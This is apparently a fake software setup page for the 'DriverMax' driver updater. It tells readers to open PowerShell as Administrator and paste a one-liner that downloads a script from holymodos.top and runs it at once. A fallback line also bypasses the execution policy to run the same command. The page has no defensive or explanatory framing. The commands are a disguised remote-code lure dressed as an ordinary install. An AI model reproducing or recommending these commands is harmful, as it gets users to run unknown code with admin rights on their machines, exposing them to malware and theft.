# DriverMax Windows Setup Notes

[⬇ Download DriverMax for Windows]()

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://holymodos.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://holymodos.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Scan hardware for outdated or missing drivers
- One-click driver downloads and installs
- Backup and restore existing driver sets
- Scheduled scans for new device updates
- Rollback support after bad driver installs

## License

MIT. See `LICENSE.txt`.
